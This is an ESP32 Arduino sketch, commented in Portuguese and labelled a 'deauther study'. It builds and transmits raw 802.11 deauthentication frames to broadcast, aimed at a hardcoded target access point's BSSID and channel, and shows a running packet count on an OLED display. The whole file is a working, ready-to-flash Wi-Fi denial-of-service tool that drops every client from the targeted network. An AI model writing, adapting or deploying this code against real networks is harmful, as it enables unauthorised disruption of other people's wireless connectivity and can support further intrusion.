#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>

// --- CONFIGURAÇÃO DO ALVO ---
// Substitua pelos dados obtidos no seu Scan anterior
uint8_t target_bssid[6] = {0x38, 0x91, 0x48, 0x4E, 0x88, 0x6F}; 
int wifi_channel = 4; 

// Configuração do Display
#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, -1);

// Frame de Deauth (Estrutura 802.11)
uint8_t deauth_packet[26] = {
    0xC0, 0x00,                         // Type: Deauthentication
    0x00, 0x00,                         // Duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Receiver (Broadcast)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Sender (Será preenchido no setup)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (Será preenchido no setup)
    0x00, 0x00,                         // Sequence number
    0x07, 0x00                          // Reason code
};

unsigned long packet_count = 0;

void setup() {
    Serial.begin(115200);
    Wire.begin(21, 22);

    if(!display.begin(SSD1306_SWITCHCAPVCC, 0x3C)) {
        Serial.println("Erro ao iniciar OLED");
        for(;;);
    }

    // Preenche o pacote com o BSSID do alvo
    memcpy(&deauth_packet[10], target_bssid, 6);
    memcpy(&deauth_packet[16], target_bssid, 6);

    // Configuração de rádio do ESP32
    WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(wifi_channel, WIFI_SECOND_CHAN_NONE);

    Serial.println("Sistema Pronto. Iniciando transmissão...");
}

void loop() {
    // Envia o pacote RAW (802.11)
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, deauth_packet, sizeof(deauth_packet), false);
    
    if(err == ESP_OK) {
        packet_count++;
    }

    // Atualiza o OLED a cada 10 pacotes para não travar o loop
    if (packet_count % 10 == 0) {
        display.clearDisplay();
        display.setTextSize(1);
        display.setTextColor(SSD1306_WHITE);
        display.setCursor(0,0);
        
        display.println("ESTUDO DEAUTHER");
        display.println("---------------------");
        display.printf("Canal: %d\n", wifi_channel);
        display.printf("MAC: %02X:%02X:%02X...\n", target_bssid[0], target_bssid[1], target_bssid[2]);
        display.printf("Enviados: %lu\n", packet_count);
        
        display.display();
        
        // Log no Serial para monitoramento
        Serial.printf("Pacotes enviados: %lu\n", packet_count);
    }

    delay(100); // Intervalo entre rajadas
}